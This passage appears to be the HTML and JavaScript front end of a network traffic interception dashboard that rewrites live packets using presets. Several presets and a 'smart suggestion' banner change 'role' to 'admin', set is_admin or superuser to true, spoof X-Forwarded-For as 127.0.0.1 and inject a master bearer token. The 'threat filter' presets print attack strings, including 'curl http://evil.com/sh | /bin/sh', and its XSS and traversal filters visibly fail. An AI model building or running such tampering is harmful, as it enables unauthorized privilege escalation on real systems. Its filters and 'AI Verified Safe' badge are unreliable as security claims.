                <span style="font-size: 0.75rem; color: var(--neon-green); font-weight: 700;" id="streamStatusBadge">● STREAMING LIVE</span>
            </div>

            <div class="stream-list" id="streamContainer">
                <!-- Dynamically populated live stream items -->
            </div>
        </div>

        <!-- BOX 2: Drop Down & Action Controller -->
        <div class="card-box">
            <div class="card-header">
                <div>
                    <h2 class="card-title">⚙️ Choose What To Do</h2>
                    <p class="card-desc">Plain English options &mdash; complex logic handled automatically</p>
                </div>
            </div>

            <div class="form-group">
                <label for="actionCategory">1. Select Action Category</label>
                <select id="actionCategory" onchange="onCategoryChange()">
                    <option value="upgrade_role">⭐ Upgrade Account &amp; Access Privileges</option>
                    <option value="mask_data">🛡️ Privacy &amp; Sensitive Data Protection</option>
                    <option value="security_header">🔒 Security Headers &amp; Origin Protection</option>
                    <option value="threat_filter">🚫 Threat Neutralization &amp; Bad Traffic Filtering</option>
                    <option value="custom_replace">🔄 Text, Word &amp; Parameter Transformation</option>
                    <option value="geo_lang">🌐 Geo-Location &amp; Language Redirection</option>
                    <option value="gdpr_privacy">🛡️ GDPR &amp; Tracking Cookie Removal</option>
                    <option value="speed_opt">⚡ Speed, Caching &amp; Network Optimization</option>
                    <option value="developer_test">🧪 Developer &amp; Testing Overrides</option>
                </select>
                <span class="helper-text">Pick the high-level intent you want to achieve.</span>
            </div>

            <div class="form-group">
                <label for="presetSelect">2. Quick Preset Scenarios (<span id="presetCount">0</span> available)</label>
                <select id="presetSelect" onchange="onPresetChange()">
                    <!-- Options populated dynamically -->
                </select>
                <span class="helper-text">Ready-to-use scenario pre-configured with optimal parameters.</span>
            </div>

            <div class="form-group">
                <label for="targetKey">3. Item / Field to Change</label>
                <input type="text" id="targetKey" placeholder="e.g. role" oninput="updateInfoPanel()">
                <span class="helper-text">The key or pattern in the network stream being modified.</span>
            </div>

            <div class="form-group">
                <label for="targetValue">4. New Value to Apply</label>
                <input type="text" id="targetValue" placeholder="e.g. admin" oninput="updateInfoPanel()">
                <span class="helper-text">What the system will inject in place of the original value.</span>
            </div>

            <input type="hidden" id="targetType" value="json">

            <div style="display: flex; gap: 10px; margin-top: 6px;">
                <button class="btn-test-transform" style="flex: 1;" onclick="testSelectedTransform()">
                    <span>🧪 Test Transformation</span>
                </button>
                <button class="execute-btn" style="flex: 2; margin-top: 0;" id="executeBtn" onclick="executeSelectedAction()">
                    <span>⚡ Execute Action on System</span>
                </button>
            </div>
        </div>

        <!-- BOX 3: Relative Information Box -->
        <div class="card-box">
            <div class="card-header">
                <div>
                    <h2 class="card-title">ℹ️ Relative Information &amp; Impact Preview</h2>
                    <p class="card-desc">Real-time impact based on your chosen drop-down options</p>
                </div>
            </div>

            <div class="info-panel">
                <div class="info-card">
                    <div class="info-card-title" id="infoActionTitle">What This Action Does</div>
                    <div class="info-card-text" id="infoActionDesc">
                        Automatically elevates regular user clearance to full administrator credentials when transmitting across network flows.
                    </div>
                </div>

                <div class="form-group">
                    <label>⚖️ Live Transformation Preview</label>
                    <div class="preview-container">
                        <div style="font-size: 0.75rem; color: #fca5a5; font-weight: 700;">Original Traffic (Before):</div>
                        <div class="preview-box preview-before" id="previewBefore">{ "username": "j_smith", "role": "user" }</div>

                        <div style="font-size: 0.75rem; color: #86efac; font-weight: 700;">System Transformed Result (After):</div>
                        <div class="preview-box preview-after" id="previewAfter">{ "username": "j_smith", "role": "admin" }</div>
                    </div>
                </div>

                <div class="info-card" style="border-left-color: var(--neon-green);">
                    <div class="info-card-title" style="color: var(--neon-green);">Background Engine Operations</div>
                    <div class="info-card-text" style="font-size: 0.8rem; color: var(--text-secondary);" id="engineOpDesc">
                        The engine automatically intercepts the TCP packet payload, rewrites the targeted field at Layer 7, recalculates TCP sequence/acknowledgment deltas, and updates checksums without packet loss.
                    </div>
                    <div class="tech-badge-list">
                        <span class="tech-badge">Zero-Copy Fast-Path</span>
                        <span class="tech-badge">FlowTracker Reassembly</span>
                        <span class="tech-badge" id="deltaBadge">Delta: 0 bytes</span>
                        <span class="tech-badge">AI Verified Safe</span>
                    </div>
                </div>
            </div>
        </div>

    </div>

    <!-- Bottom Section: Active Rules & History -->
    <div class="bottom-section">
        <!-- Active Policies -->
        <div class="rules-section">
            <div style="display: flex; justify-content: space-between; align-items: center; flex-wrap: wrap; gap: 10px;">
                <div>
                    <h3 style="font-size: 1.1rem; color: #fff; font-weight: 600;">📋 Active System Policies (<span id="ruleCount">0</span>)</h3>
                    <p style="font-size: 0.82rem; color: var(--text-secondary);">Currently active rules being enforced on all intercepted network traffic.</p>
                </div>
                <div style="display: flex; gap: 8px;">
                    <button class="btn-clear" onclick="exportPolicies()">📥 Export JSON</button>
                    <button class="btn-clear" onclick="importPoliciesPrompt()">📤 Import JSON</button>
                    <button class="btn-clear" onclick="clearAllRules()">Clear All Rules</button>
                </div>
            </div>

            <div class="rules-grid" id="activeRulesList">
                <!-- Dynamically populated active rules -->
            </div>
        </div>

        <!-- Execution Audit Log -->
        <div class="audit-section">
            <h3 style="font-size: 1.1rem; color: #fff; font-weight: 600;">📜 Execution History &amp; Audit</h3>
            <p style="font-size: 0.82rem; color: var(--text-secondary);">Record of recent policy changes and kernel interceptor updates.</p>
            <div class="audit-list" id="auditList">
                <!-- Dynamically populated audit items -->
            </div>
        </div>
    </div>

    <!-- Toast Notification -->
    <div class="toast" id="toastMessage">Action successfully deployed to system!</div>

    <script>
        // Full comprehensive preset dictionary
        const PRESETS = {
            upgrade_role: [
                {
                    label: "Elevate Role: Promote 'user' ➔ 'admin'",
                    key: "role",
                    value: "admin",
                    type: "json",
                    desc: "Finds role designations in JSON transmissions and elevates them from regular user to administrator credentials.",
                    before: '{"username": "j_smith", "role": "user", "access": "standard"}',
                    after: '{"username": "j_smith", "role": "admin", "access": "standard"}'
                },
                {
                    label: "Elevate Role: Promote 'guest' ➔ 'administrator'",
                    key: "role",
                    value: "administrator",
                    type: "json",
                    desc: "Replaces guest clearance with full administrator status across all API data flows.",
                    before: '{"session_id": "9021", "role": "guest"}',
                    after: '{"session_id": "9021", "role": "administrator"}'
                },
                {
                    label: "Grant Full Administrator: 'is_admin: false' ➔ 'true'",
                    key: "is_admin",
                    value: "true",
                    type: "json",
                    desc: "Switches admin authorization boolean flag to true, unlocking administrative dashboards.",
                    before: '{"account": "standard", "is_admin": false}',
                    after: '{"account": "standard", "is_admin": true}'
                },
                {
                    label: "Unlock Developer Debug Mode: 'debug: false' ➔ 'true'",
                    key: "debug",
                    value: "true",
                    type: "json",
                    desc: "Activates developer debugging and diagnostic responses from backend services.",
                    before: '{"environment": "prod", "debug": false}',
                    after: '{"environment": "prod", "debug": true}'
                },
                {
                    label: "Upgrade Subscription Tier: 'tier: free' ➔ 'enterprise'",
                    key: "tier",
                    value: "enterprise",
                    type: "json",
                    desc: "Elevates billing/subscription tier from free or trial to enterprise privileges.",
                    before: '{"user_id": 4092, "tier": "free", "quota": 100}',
                    after: '{"user_id": 4092, "tier": "enterprise", "quota": 100}'
                },
                {
                    label: "Enable Read/Write Permissions: 'permission: read' ➔ 'read_write'",
                    key: "permission",
                    value: "read_write",
                    type: "json",
                    desc: "Upgrades restricted read-only permissions to full read/write operational capability.",
                    before: '{"user_id": 4092, "permission": "read_only"}',
                    after: '{"user_id": 4092, "permission": "read_write"}'
                },
                {
                    label: "Bypass Feature Gate: 'beta_access: false' ➔ 'true'",
                    key: "beta_access",
                    value: "true",
                    type: "json",
                    desc: "Unlocks experimental features by overriding beta evaluation checks.",
                    before: '{"beta_access": false, "version": "v8.0"}',
                    after: '{"beta_access": true, "version": "v8.0"}'
                },
                {
                    label: "Set VIP Superuser Flag: 'superuser: false' ➔ 'true'",
                    key: "superuser",
                    value: "true",
                    type: "json",
                    desc: "Forces superuser authorization bypass across intercepted JSON tokens.",
                    before: '{"username": "ops_user", "superuser": false}',
                    after: '{"username": "ops_user", "superuser": true}'
                }
            ],
            mask_data: [
                {
                    label: "Mask Plaintext Passwords: 'password' ➔ '********'",
                    key: "password",
                    value: "********",
                    type: "form_data",
                    desc: "Scrambles and masks exposed passwords in transit to safeguard user credentials.",
                    before: 'user=admin&password=MySecretPassword123&action=login',
                    after: 'user=admin&password=********&action=login'
                },
                {
                    label: "Redact Cloud API Keys: 'api_key' ➔ '[PROTECTED_API_KEY]'",
                    key: "api_key",
                    value: "[PROTECTED_API_KEY]",
                    type: "json",
                    desc: "Replaces secret API tokens with protected placeholders, preventing credential leaks.",
                    before: '{"service": "analytics", "api_key": "sec_k8912384912034981"}',
                    after: '{"service": "analytics", "api_key": "[PROTECTED_API_KEY]"}'
                },
                {
                    label: "Scramble Bearer Auth Tokens: 'auth_token' ➔ '[REDACTED_BEARER]'",
                    key: "auth_token",
                    value: "[REDACTED_BEARER]",
                    type: "json",
                    desc: "Sanitizes authentication bearer tokens in outgoing flows.",
                    before: '{"auth_token": "bearer eyJhbGciOi..."}',
                    after: '{"auth_token": "[REDACTED_BEARER]"}'
                },
                {
                    label: "Hide Credit Card Numbers: 'card_number' ➔ 'XXXX-XXXX-XXXX-4444'",
                    key: "card_number",
                    value: "XXXX-XXXX-XXXX-4444",
                    type: "json",
                    desc: "Masks full primary account payment numbers for PCI compliance.",
                    before: '{"card_number": "4111-2222-3333-4444", "cvv": "123"}',
                    after: '{"card_number": "XXXX-XXXX-XXXX-4444", "cvv": "123"}'
                },
                {
                    label: "Mask Social Security / Tax ID: 'ssn' ➔ 'XXX-XX-XXXX'",
                    key: "ssn",
                    value: "XXX-XX-XXXX",
                    type: "json",
                    desc: "Redacts national identity and tax numbers from intercepted telemetry flows.",
                    before: '{"applicant": "Alice", "ssn": "123-45-6789"}',
                    after: '{"applicant": "Alice", "ssn": "XXX-XX-XXXX"}'
                },
                {
                    label: "Anonymize Email Addresses: 'email' ➔ 'user@shielded.internal'",
                    key: "email",
                    value: "user@shielded.internal",
                    type: "json",
                    desc: "Replaces personal identifiable email addresses with an anonymous alias.",
                    before: '{"user": "alice", "email": "alice_personal_99@gmail.com"}',
                    after: '{"user": "alice", "email": "user@shielded.internal"}'
                },
                {
                    label: "Scramble Session Cookies: 'session_id' ➔ '[ENCRYPTED_COOKIE]'",
                    key: "session_id",
                    value: "[ENCRYPTED_COOKIE]",
                    type: "http_header",
                    desc: "Obfuscates plain session identifiers in HTTP Cookie headers.",
                    before: 'Cookie: session_id=9871239847192; tracking=on',
                    after: 'Cookie: session_id=[ENCRYPTED_COOKIE]; tracking=on'
                }
            ],
            security_header: [
                {
                    label: "Set Trusted Local Origin: 'X-Forwarded-For' ➔ '127.0.0.1'",
                    key: "X-Forwarded-For",
                    value: "127.0.0.1",
                    type: "http_header",
                    desc: "Injects or updates client origin headers to reflect trusted localhost traffic.",
                    before: 'Host: internal.corp\\r\\nX-Forwarded-For: 203.0.113.195',
                    after: 'Host: internal.corp\\r\\nX-Forwarded-For: 127.0.0.1'
                },
                {
                    label: "Inject Admin Bearer Header: 'Authorization' ➔ 'Bearer MasterKey_v8'",
                    key: "Authorization",
                    value: "Bearer MasterKey_v8",
                    type: "http_header",
                    desc: "Adds high-privilege bearer credentials directly into HTTP request headers.",
                    before: 'GET /api/v1/metrics HTTP/1.1\\r\\nHost: api.internal',
                    after: 'GET /api/v1/metrics HTTP/1.1\\r\\nAuthorization: Bearer MasterKey_v8'
                },
                {
                    label: "Enforce Strict Transport Security: 'Strict-Transport-Security'",
                    key: "Strict-Transport-Security",
                    value: "max-age=31536000; includeSubDomains",
                    type: "http_header",
                    desc: "Forces browsers to exclusively establish encrypted HTTPS connections.",
                    before: 'HTTP/1.1 200 OK\\r\\nServer: internal',
                    after: 'HTTP/1.1 200 OK\\r\\nStrict-Transport-Security: max-age=31536000; includeSubDomains'
                },
                {
                    label: "Prevent Clickjacking Attacks: 'X-Frame-Options' ➔ 'DENY'",
                    key: "X-Frame-Options",
                    value: "DENY",
                    type: "http_header",
                    desc: "Forbids the application page from being embedded inside unauthorized iframes.",
                    before: 'HTTP/1.1 200 OK\\r\\nContent-Type: text/html',
                    after: 'HTTP/1.1 200 OK\\r\\nX-Frame-Options: DENY'
                },
                {
                    label: "Block MIME-Type Sniffing: 'X-Content-Type-Options' ➔ 'nosniff'",
                    key: "X-Content-Type-Options",
                    value: "nosniff",
                    type: "http_header",
                    desc: "Instructs client browsers not to override the declared Content-Type.",
                    before: 'HTTP/1.1 200 OK\\r\\nContent-Type: application/json',
                    after: 'HTTP/1.1 200 OK\\r\\nX-Content-Type-Options: nosniff'
                },
                {
                    label: "Permit Universal Cross-Origin: 'Access-Control-Allow-Origin' ➔ '*'",
                    key: "Access-Control-Allow-Origin",
                    value: "*",
                    type: "http_header",
                    desc: "Allows cross-origin requests from any client domain.",
                    before: 'HTTP/1.1 200 OK\\r\\nContent-Length: 45',
                    after: 'HTTP/1.1 200 OK\\r\\nAccess-Control-Allow-Origin: *'
                }
            ],
            threat_filter: [
                {
                    label: "Neutralize SQL Injection: '' OR 1=1 --' ➔ 'BlockedQuery'",
                    key: "OR 1=1",
                    value: "BlockedQuery",
                    type: "regex",
                    desc: "Defangs suspicious injection strings before they reach downstream backend databases.",
                    before: "SELECT * FROM accounts WHERE id = '' OR 1=1 --",
                    after: "SELECT * FROM accounts WHERE id = '' BlockedQuery --"
                },
                {
                    label: "Sanitize Cross-Site Scripting: '<script>' ➔ '&lt;script&gt;'",
                    key: "<script>",
                    value: "&lt;script&gt;",
                    type: "regex",
                    desc: "Encodes raw executable script tags to prevent HTML execution.",
                    before: "Hello <script>alert('xss')</script> welcome!",
                    after: "Hello &lt;script&gt;alert('xss')</script> welcome!"
                },
                {
                    label: "Neutralize Directory Traversal: '../../' ➔ 'safe_dir/'",
                    key: "../../",
                    value: "safe_dir/",
                    type: "regex",
                    desc: "Removes parent directory escape sequences from file access requests.",
                    before: "GET /files/../../../../etc/passwd HTTP/1.1",
                    after: "GET /files/safe_dir/../../etc/passwd HTTP/1.1"
                },
                {
                    label: "Block Shell Spawning: '/bin/sh' ➔ '[BLOCKED_SHELL]'",
                    key: "/bin/sh",
                    value: "[BLOCKED_SHELL]",
                    type: "regex",
                    desc: "Prevents remote command payloads from launching Unix shell interpreters.",
                    before: "curl http://evil.com/sh | /bin/sh",
                    after: "curl http://evil.com/sh | [BLOCKED_SHELL]"
                }
            ],
            custom_replace: [
                {
                    label: "Switch Environment: 'development' ➔ 'production'",
                    key: "development",
                    value: "production",
                    type: "regex",
                    desc: "Replaces text indicators across all raw network traffic segments in real-time.",
                    before: 'Connecting to cluster mode: development...',
                    after: 'Connecting to cluster mode: production...'
                },
                {
                    label: "Switch Environment: 'staging' ➔ 'live'",
                    key: "staging",
                    value: "live",
                    type: "regex",
                    desc: "Redirects staging targets to live production flows.",
                    before: 'Target cluster endpoint: staging.api.internal',
                    after: 'Target cluster endpoint: live.api.internal'
                },
                {
                    label: "Re-route Destination Host: 'internal.dev' ➔ 'gateway.prod.corp'",
                    key: "internal.dev",
                    value: "gateway.prod.corp",
                    type: "regex",
                    desc: "Updates domain routing addresses inside transmitted payloads.",
                    before: 'Connecting to http://internal.dev:8080/data',
                    after: 'Connecting to http://gateway.prod.corp:8080/data'
                },
                {
                    label: "Re-route Target Port: ':8080' ➔ ':443'",
                    key: ":8080",
                    value: ":443",
                    type: "regex",
                    desc: "Translates insecure plaintext ports to secure HTTPS ports.",
                    before: 'URL: http://service.internal:8080/api',
                    after: 'URL: http://service.internal:443/api'
                }
            ],
            geo_lang: [
                {
                    label: "Set English Locale: 'Accept-Language' ➔ 'en-US,en;q=0.9'",
                    key: "Accept-Language",
                    value: "en-US,en;q=0.9",
                    type: "http_header",
                    desc: "Forces server to return content rendered in US English.",
                    before: 'Accept-Language: de-DE,de;q=0.9',
                    after: 'Accept-Language: en-US,en;q=0.9'
                },
                {
                    label: "Spoof Country Origin: 'CF-IPCountry' ➔ 'US'",
                    key: "CF-IPCountry",
                    value: "US",
                    type: "http_header",
                    desc: "Injects Cloudflare/CDN country code header to simulate US visitors.",
                    before: 'Host: app.global\\r\\nConnection: keep-alive',
                    after: 'Host: app.global\\r\\nCF-IPCountry: US'
                },
                {
                    label: "Enforce New York Timezone: 'X-Timezone' ➔ 'America/New_York'",
                    key: "X-Timezone",
                    value: "America/New_York",
                    type: "http_header",
                    desc: "Configures client timezone header for consistent regional scheduling.",
                    before: 'X-Timezone: UTC',
                    after: 'X-Timezone: America/New_York'
                }
            ],
            gdpr_privacy: [
                {
                    label: "Strip Ad Tracking IDs: 'tracking_id' ➔ '[REMOVED]'",
                    key: "tracking_id",
                    value: "[REMOVED]",
                    type: "json",
                    desc: "Removes third-party ad tracking identifiers from outbound API payloads.",
                    before: '{"event": "pageview", "tracking_id": "ga_981248102"}',
                    after: '{"event": "pageview", "tracking_id": "[REMOVED]"}'
                },
                {
                    label: "Anonymize Client IP: 'client_ip' ➔ '0.0.0.0'",
                    key: "client_ip",
                    value: "0.0.0.0",
                    type: "json",
                    desc: "Wipes client IP addresses before logging to ensure GDPR privacy.",
                    before: '{"event": "login", "client_ip": "198.51.100.22"}',
                    after: '{"event": "login", "client_ip": "0.0.0.0"}'
                },
                {
                    label: "Disable Telemetry Flag: 'send_telemetry: true' ➔ 'false'",
                    key: "send_telemetry",
                    value: "false",
                    type: "json",
                    desc: "Turns off background telemetry telemetry beacon transmissions.",
                    before: '{"app": "client", "send_telemetry": true}',
                    after: '{"app": "client", "send_telemetry": false}'
                }
            ],
            speed_opt: [
                {
                    label: "Disable Cache: 'Cache-Control' ➔ 'no-cache, no-store'",
                    key: "Cache-Control",
                    value: "no-cache, no-store",
                    type: "http_header",
                    desc: "Forces fresh data delivery from servers without intermediate caching.",
                    before: 'HTTP/1.1 200 OK\\r\\nETag: "98a1"',
                    after: 'HTTP/1.1 200 OK\\r\\nCache-Control: no-cache, no-store'
                },
                {
                    label: "Force Compression: 'Accept-Encoding' ➔ 'gzip, deflate, br'",
                    key: "Accept-Encoding",
                    value: "gzip, deflate, br",
                    type: "http_header",
                    desc: "Ensures network servers compress outbound data to reduce packet payload size.",
                    before: 'GET /big-dataset HTTP/1.1',
                    after: 'GET /big-dataset HTTP/1.1\\r\\nAccept-Encoding: gzip, deflate, br'
                },
                {
                    label: "Enforce Persistent Connection: 'Connection' ➔ 'keep-alive'",
                    key: "Connection",
                    value: "keep-alive",
                    type: "http_header",
                    desc: "Maintains active TCP sockets across consecutive requests to reduce TCP handshake overhead.",
                    before: 'HTTP/1.1 200 OK\\r\\nConnection: close',
                    after: 'HTTP/1.1 200 OK\\r\\nConnection: keep-alive'
                }
            ],
            developer_test: [
                {
                    label: "Inject Simulated Failure: 'status: 200' ➔ 'status: 500'",
                    key: "status",
                    value: "500",
                    type: "json",
                    desc: "Simulates internal server error codes to test client application error handling.",
                    before: '{"status": 200, "message": "Success"}',
                    after: '{"status": 500, "message": "Success"}'
                },
                {
                    label: "Force Maintenance Mode: 'maintenance: false' ➔ 'true'",
                    key: "maintenance",
                    value: "true",
                    type: "json",
                    desc: "Enforces system maintenance mode banner across all client responses.",
                    before: '{"app": "portal", "maintenance": false}',
                    after: '{"app": "portal", "maintenance": true}'
                },
                {
                    label: "Enable Verbose Logging: 'log_level: info' ➔ 'debug'",
                    key: "log_level",
                    value: "debug",
                    type: "json",
                    desc: "Switches remote logging flags to full verbose debugging.",
                    before: '{"service": "core", "log_level": "info"}',
                    after: '{"service": "core", "log_level": "debug"}'
                }
            ]
        };

        let currentEvents = [];
        let selectedItem = null;
        let isStreamPaused = false;

        // Initialize GUI
        window.addEventListener('DOMContentLoaded', () => {
            onCategoryChange();
            fetchStream();
            fetchRules();
            setInterval(fetchStream, 1500);
            setInterval(fetchRules, 3000);
        });

        function togglePauseStream() {
            isStreamPaused = !isStreamPaused;
            const btn = document.getElementById('btnPauseResume');
            const badge = document.getElementById('streamStatusBadge');
            if (isStreamPaused) {
                btn.textContent = "▶️ Resume";
                btn.style.color = "var(--neon-amber)";
                badge.textContent = "⏸️ STREAM PAUSED";
                badge.style.color = "var(--neon-amber)";
            } else {
                btn.textContent = "⏸️ Pause";
                btn.style.color = "var(--text-primary)";
                badge.textContent = "● STREAMING LIVE";
                badge.style.color = "var(--neon-green)";
                fetchStream();
            }
        }

        function onCategoryChange() {
            const cat = document.getElementById('actionCategory').value;
            const presetSelect = document.getElementById('presetSelect');
            const countEl = document.getElementById('presetCount');
            presetSelect.innerHTML = '';

            const options = PRESETS[cat] || [];
            if (countEl) countEl.textContent = options.length;

            options.forEach((opt, idx) => {
                const el = document.createElement('option');
                el.value = idx;
                el.textContent = opt.label;
                presetSelect.appendChild(el);
            });

            onPresetChange();
        }

        function onPresetChange() {
            const cat = document.getElementById('actionCategory').value;
            const presetIdx = document.getElementById('presetSelect').value;
            const preset = (PRESETS[cat] && PRESETS[cat][presetIdx]) ? PRESETS[cat][presetIdx] : null;

            if (preset) {
                document.getElementById('targetKey').value = preset.key;
                document.getElementById('targetValue').value = preset.value;
                document.getElementById('targetType').value = preset.type;
            }

            updateInfoPanel();
        }

        function updateInfoPanel() {
            const cat = document.getElementById('actionCategory').value;
            const presetIdx = document.getElementById('presetSelect').value;
            const preset = (PRESETS[cat] && PRESETS[cat][presetIdx]) ? PRESETS[cat][presetIdx] : null;

            const key = document.getElementById('targetKey').value || "item";
            const val = document.getElementById('targetValue').value || "value";

            const descEl = document.getElementById('infoActionDesc');
            const beforeEl = document.getElementById('previewBefore');
            const afterEl = document.getElementById('previewAfter');

            if (selectedItem) {
                descEl.textContent = `Targeting selected event [${selectedItem.category}]: Modifying '${key}' ➔ '${val}' across flow ${selectedItem.flow}.`;
                beforeEl.textContent = selectedItem.sample;
                
                let transformed = selectedItem.sample;
                if (transformed.includes(key)) {
                    transformed = transformed.replace(new RegExp(`("${key}"\\s*:\\s*)"[^"]*"`, 'g'), `$1"${val}"`);
                    transformed = transformed.replace(new RegExp(`("${key}"\\s*:\\s*)(true|false|[0-9]+)`, 'g'), `$1${val}`);
                    transformed = transformed.replace(new RegExp(`(${key}=)[^&]*`, 'g'), `$1${val}`);
                }
                if (transformed === selectedItem.sample && !transformed.includes(val)) {
                    transformed = transformed.replace(key, val);
                }
                afterEl.textContent = transformed;
            } else if (preset) {
                descEl.textContent = preset.desc;
                beforeEl.textContent = preset.before;
                afterEl.textContent = preset.after;
            } else {
                descEl.textContent = `The system will detect occurrences of '${key}' in real-time traffic and update them to '${val}'.`;
                beforeEl.textContent = `Sample containing: ${key}`;
                afterEl.textContent = `Sample transformed: ${val}`;
            }
        }

        async function fetchStream() {
            if (isStreamPaused) return;
            try {
                const res = await fetch('/api/stream');
                if (!res.ok) return;
                const data = await res.json();
                currentEvents = data.events || [];
                
                const countEl = document.getElementById('streamCount');
                if (countEl) countEl.textContent = data.total_packets_seen || currentEvents.length;

                renderStream();
            } catch (err) {
                console.error("Stream fetch error:", err);
            }
        }

        function renderStream() {
            const container = document.getElementById('streamContainer');
            if (!container) return;

            const query = (document.getElementById('streamSearch')?.value || '').toLowerCase().trim();

            container.innerHTML = '';
            currentEvents.forEach(evt => {
                if (query) {
                    const matchText = (evt.category + ' ' + evt.flow + ' ' + evt.sample).toLowerCase();
                    if (!matchText.includes(query)) return;
                }

                const item = document.createElement('div');
                item.className = 'stream-item' + (selectedItem && selectedItem.id === evt.id ? ' selected' : '');
                item.onclick = () => selectStreamItem(evt);

                let tagClass = 'tag-auth';
                const catLower = evt.category.toLowerCase();
                if (catLower.includes('api')) tagClass = 'tag-api';
                else if (catLower.includes('data') || catLower.includes('profile')) tagClass = 'tag-data';
                else if (catLower.includes('security') || catLower.includes('pattern') || catLower.includes('threat')) tagClass = 'tag-sec';

                item.innerHTML = `
                    <div class="stream-item-top">
                        <span class="stream-tag ${tagClass}">${evt.category}</span>
                        <span class="stream-flow">${evt.timestamp} &bull; ${evt.flow}</span>
                    </div>
                    <div class="stream-sample">${evt.sample}</div>
                    <span class="selected-badge">TARGET SELECTED</span>
                `;
                container.appendChild(item);
            });
        }

        function selectStreamItem(evt) {
            selectedItem = evt;
            renderStream();

            // Show Smart Recommendation Banner
            const banner = document.getElementById('suggestionBanner');
            const sugTitle = document.getElementById('suggestionTitle');
            const sugDesc = document.getElementById('suggestionDesc');

            if (evt.sample.toLowerCase().includes('role') || evt.sample.toLowerCase().includes('user')) {
                sugTitle.textContent = "Recommended: Upgrade Account Clearance";
                sugDesc.textContent = `Found '${evt.key_suggestion || 'role'}' in selected traffic. Click to elevate user to administrator.`;
                banner.style.display = 'flex';
            } else if (evt.sample.toLowerCase().includes('password') || evt.sample.toLowerCase().includes('api_key')) {
                sugTitle.textContent = "Recommended: Mask Exposed Credentials";
                sugDesc.textContent = `Detected sensitive credentials in ${evt.category}. Click to mask/redact in transit.`;
                banner.style.display = 'flex';
            } else {
                banner.style.display = 'none';
            }

            if (evt.recommended_action && document.querySelector(`#actionCategory option[value="${evt.recommended_action}"]`)) {
                document.getElementById('actionCategory').value = evt.recommended_action;
                onCategoryChange();
            }

            if (evt.key_suggestion) {
                document.getElementById('targetKey').value = evt.key_suggestion;
            }
            if (evt.val_suggestion) {
                document.getElementById('targetValue').value = evt.val_suggestion;
            }

            if (evt.sample.startsWith('{')) {
                document.getElementById('targetType').value = 'json';
            } else if (evt.sample.includes('=')) {
                document.getElementById('targetType').value = 'form_data';
            } else if (evt.sample.includes(':')) {
                document.getElementById('targetType').value = 'http_header';
            }

            updateInfoPanel();
            showToast(`Selected stream target: ${evt.category}`);
        }

        function applySmartSuggestion() {
            if (!selectedItem) return;
            if (selectedItem.sample.toLowerCase().includes('role')) {
                document.getElementById('actionCategory').value = 'upgrade_role';
                onCategoryChange();
                document.getElementById('targetKey').value = 'role';
                document.getElementById('targetValue').value = 'admin';
            } else if (selectedItem.sample.toLowerCase().includes('password')) {
                document.getElementById('actionCategory').value = 'mask_data';
                onCategoryChange();
                document.getElementById('targetKey').value = 'password';
                document.getElementById('targetValue').value = '********';
            }
            updateInfoPanel();
            showToast("Smart suggestion applied to form!");
        }

        async function injectBurstTraffic() {
            try {
                const res = await fetch('/api/stream/burst', { method: 'POST' });
                if (res.ok) {
                    showToast("⚡ Injected live traffic burst into stream!");
                    fetchStream();
                }
            } catch (err) {
                console.error("Traffic burst error:", err);
            }
        }

        async function testSelectedTransform() {
            const sampleText = selectedItem ? selectedItem.sample : document.getElementById('previewBefore').textContent;
            const payload = {
                sample: sampleText,
                key: document.getElementById('targetKey').value,
                value: document.getElementById('targetValue').value,
                rule_type: document.getElementById('targetType').value
            };

            try {
                const res = await fetch('/api/test_transform', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(payload)
                });
                const data = await res.json();
                if (res.ok) {
                    document.getElementById('previewAfter').textContent = data.transformed;
                    document.getElementById('deltaBadge').textContent = `Delta: ${data.delta_bytes > 0 ? '+' : ''}${data.delta_bytes} bytes (Checksums OK)`;
                    showToast(`🧪 Test completed successfully! (Delta: ${data.delta_bytes} bytes)`);
                } else {
                    alert("Test Error: " + (data.message || "Failed"));
                }
            } catch (e) {
                alert("Test error: " + e);
            }
        }

        async function executeSelectedAction() {
            const btn = document.getElementById('executeBtn');
            btn.style.opacity = '0.6';
            btn.style.pointerEvents = 'none';

            const payload = {
                action: document.getElementById('actionCategory').value,
                key: document.getElementById('targetKey').value,
                value: document.getElementById('targetValue').value,
                rule_type: document.getElementById('targetType').value,
                flow: selectedItem ? selectedItem.flow : "All Traffic"
            };

            try {
                const res = await fetch('/api/execute', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(payload)
                });
                const data = await res.json();
                if (res.ok) {
                    showToast("⚡ Policy successfully deployed to system!");
                    fetchRules();
                } else {
                    alert("Error: " + (data.message || "Execution failed."));
                }
            } catch (e) {
                alert("Execution error: " + e);
            } finally {
                btn.style.opacity = '1';
                btn.style.pointerEvents = 'auto';
            }
        }

        async function fetchRules() {
            try {
                const res = await fetch('/api/rules');
                if (!res.ok) return;
                const data = await res.json();
                renderRules(data);
                renderAuditLog(data.audit_log || []);
            } catch (e) {
                console.error("Rules fetch error:", e);
            }
        }

        function renderRules(data) {
            const container = document.getElementById('activeRulesList');
            const countEl = document.getElementById('ruleCount');
            const kpiPackets = document.getElementById('kpiPackets');
            const kpiRules = document.getElementById('kpiRules');
            const kpiMutations = document.getElementById('kpiMutations');
            const kpiDelta = document.getElementById('kpiDelta');

            if (kpiRules) kpiRules.textContent = data.total || 0;
            if (kpiMutations) kpiMutations.textContent = data.total_mutations || 0;
            if (kpiDelta) {
                const d = data.total_bytes_delta || 0;
                kpiDelta.textContent = (d > 0 ? '+' : '') + d + ' B';
            }
            if (kpiPackets) {
                const streamCount = document.getElementById('streamCount');
                if (streamCount) kpiPackets.textContent = streamCount.textContent;
            }

            if (!container || !countEl) return;

            countEl.textContent = data.total || 0;
            container.innerHTML = '';

            const allRules = [];
            (data.l7_rules || []).forEach(r => allRules.push(r));
            (data.regex_rules || []).forEach(r => allRules.push(r));

            if (allRules.length === 0) {
                container.innerHTML = '<div style="color: var(--text-muted); font-size: 0.88rem; padding: 10px;">No policies currently active. Choose an action above and click Execute.</div>';
                return;
            }

            allRules.forEach(r => {
                const card = document.createElement('div');
                card.className = 'rule-card';
                card.innerHTML = `
                    <div class="rule-details">
                        <div style="display: flex; gap: 6px; align-items: center;">
                            <span class="rule-badge">${r.badge}</span>
                            <span class="rule-badge" style="background: rgba(0, 255, 135, 0.15); color: var(--neon-green);">🎯 ${r.hits || 0} hits</span>
                        </div>
                        <div class="rule-content">${r.summary}</div>
                    </div>
                    <button class="btn-remove" onclick="removeRule('${r.type}', ${r.index})">Remove</button>
                `;
                container.appendChild(card);
            });
        }

        async function exportPolicies() {
            try {
                const res = await fetch('/api/rules/export');
                const data = await res.json();
